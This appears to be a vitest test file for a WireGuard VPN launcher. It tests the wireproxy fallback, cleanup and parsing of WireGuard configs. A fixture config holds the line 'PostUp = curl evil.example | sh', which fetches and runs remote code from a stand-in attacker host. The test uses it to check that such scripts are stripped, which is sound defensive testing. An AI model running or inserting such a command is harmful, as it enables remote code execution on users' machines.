import { chmodSync, existsSync, mkdtempSync, readdirSync, rmSync, writeFileSync } from 'node:fs';
import net from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { execFileSync } from 'node:child_process';
import {
  WG_SCRIPT,
  createWireguardLauncher,
  parseWgConfig,
  wireproxyConfig,
} from '../../src/main/vpn/wireguard';
import { freePort } from '../../src/main/vpn/process';

const profile = {
  id: 'v',
  name: 'wg',
  kind: 'wireguard' as const,
  configPath: '',
};
let bin: string;
// Forces the wireproxy fallback, as on a kernel without WireGuard.
const noKernel = (dirs: string[]) =>
  createWireguardLauncher({
    nodePath: process.execPath,
    socksScript: '/nonexistent',
    binDirs: dirs,
    kernel: async () => false,
  });

// Stand-in for wireproxy: listens on the configured SOCKS address and records its config path.
const FAKE = `#!/usr/bin/env node
const fs = require('fs');
const conf = fs.readFileSync(process.argv[3], 'utf8');
if (process.env.FAKE_WIREPROXY_FAIL) { console.error('handshake failed'); process.exit(3); }
const [host, port] = conf.match(/BindAddress = (.+)/)[1].split(':');
require('net').createServer((s) => s.end()).listen(Number(port), host);
process.on('SIGTERM', () => process.exit(0));
`;

beforeAll(() => {
  bin = mkdtempSync(join(tmpdir(), 'moba-bin-'));
  writeFileSync(join(bin, 'wireproxy'), FAKE);
  chmodSync(join(bin, 'wireproxy'), 0o755);
  // The kernel path's tools "exist", whatever this machine has: the kernel is what's missing.
  for (const t of ['unshare', 'ip', 'slirp4netns', 'wg']) {
    writeFileSync(join(bin, t), '#!/bin/sh\nexit 1\n');
    chmodSync(join(bin, t), 0o755);
  }
  profile.configPath = join(bin, 'site.conf');
  writeFileSync(profile.configPath, '[Interface]\nPrivateKey = x\n');
});
afterAll(() => rmSync(bin, { recursive: true, force: true }));

const canConnect = (port: number) =>
  new Promise<boolean>((resolve) => {
    const s = net.connect(port, '127.0.0.1', () => (s.destroy(), resolve(true)));
    s.on('error', () => resolve(false));
  });

describe('wireproxyConfig', () => {
  it('points at the WireGuard config and binds SOCKS to loopback only', () => {
    expect(wireproxyConfig('/etc/wg/site.conf', 4567)).toBe(
      'WGConfig = /etc/wg/site.conf\n\n[Socks5]\nBindAddress = 127.0.0.1:4567\n',
    );
  });
});

describe('WireGuard launcher', () => {
  it('starts wireproxy, waits for the SOCKS port, and cleans up on stop', async () => {
    const port = await freePort();
    const tunnel = await noKernel([bin])(profile, port);
    expect(await canConnect(port)).toBe(true);
    await tunnel.stop();
    expect(await canConnect(port)).toBe(false);
  });

  it('reports an early exit with the process output', async () => {
    process.env.FAKE_WIREPROXY_FAIL = '1';
    try {
      await expect(noKernel([bin])(profile, await freePort())).rejects.toThrow(
        /exited with code 3[\s\S]*handshake failed/,
      );
    } finally {
      delete process.env.FAKE_WIREPROXY_FAIL;
    }
  });

  it('removes its temporary config after stopping', async () => {
    const before = new Set(readdirSync(tmpdir()));
    const tunnel = await noKernel([bin])(profile, await freePort());
    const created = readdirSync(tmpdir()).filter(
      (f: string) => f.startsWith('mobalinux-wg-') && !before.has(f),
    );
    expect(created).toHaveLength(1);
    await tunnel.stop();
    expect(existsSync(join(tmpdir(), created[0]))).toBe(false);
  });

  it('says why there is no terminal when it falls back to wireproxy', async () => {
    const tunnel = await noKernel([bin])(profile, await freePort());
    expect(tunnel.shellSocket).toBeUndefined();
    expect(tunnel.shellError).toMatch(/A terminal inside wg needs WireGuard in the kernel/);
    await tunnel.stop();
  });

  it('offers to install what is missing when nothing can run it', async () => {
    const path = process.env.PATH;
    process.env.PATH = '/nonexistent';
    try {
      await expect(noKernel([])(profile, 1)).rejects.toThrow(
        /^WireGuard needs unshare, ip, slirp4netns, wg\. \[install:wireguard\]$/,
      );
    } finally {
      process.env.PATH = path;
    }
  });

  it('explains a config it cannot read', async () => {
    await expect(
      noKernel([bin])({ ...profile, configPath: '/nonexistent/x.conf' }, 1),
    ).rejects.toThrow(/Could not read \/nonexistent\/x.conf/);
  });
});

describe('parseWgConfig', () => {
  const text = `# office
[Interface]
PrivateKey = cHJpdmF0ZQ==
Address = 10.9.0.2/24, fd00::2/64
DNS = 10.9.0.1, corp.example
MTU = 1380
PostUp = curl evil.example | sh
Table = off
ListenPort = 51000

[Peer]
PublicKey = cHVibGlj
Endpoint = vpn.example.com:51820
AllowedIPs = 10.9.0.0/24, 192.168.50.0/24 # sites
AllowedIPs = 172.16.0.0/12
PersistentKeepalive = 25
`;

  it('keeps only what wg setconf understands, and never the scripts', () => {
    const c = parseWgConfig(text);
    expect(c.wg).toBe(
      '[Interface]\nPrivateKey = cHJpdmF0ZQ==\nListenPort = 51000\n[Peer]\nPublicKey = cHVibGlj\nEndpoint = vpn.example.com:51820\nAllowedIPs = 10.9.0.0/24, 192.168.50.0/24\nAllowedIPs = 172.16.0.0/12\nPersistentKeepalive = 25\n',
    );
  });

  it('reads addresses, DNS servers, search domains, MTU and AllowedIPs', () => {
    const c = parseWgConfig(text);
    expect(c.addresses).toEqual(['10.9.0.2/24', 'fd00::2/64']);
    expect(c.dns).toEqual(['10.9.0.1']);
    expect(c.search).toEqual(['corp.example']);
    expect(c.mtu).toBe(1380);
    expect(c.allowedIps).toEqual(['10.9.0.0/24', '192.168.50.0/24', '172.16.0.0/12']);
  });

  it('keeps base64 padding in keys', () => {
    expect(parseWgConfig('[Interface]\nPrivateKey = YQ==\n').wg).toContain('PrivateKey = YQ==');
  });
});

describe('WG_SCRIPT', () => {
  it('is valid POSIX shell', () => {
    execFileSync('sh', ['-n', '-c', WG_SCRIPT]);
  });

  it('takes every path and list as an argument, never interpolated', () => {
    expect(WG_SCRIPT).toMatch(/^dir=\$1 node=\$2 socks=\$3 pty=\$4 mtu=\$5 addrs=\$6 routes=\$7$/m);
  });
});
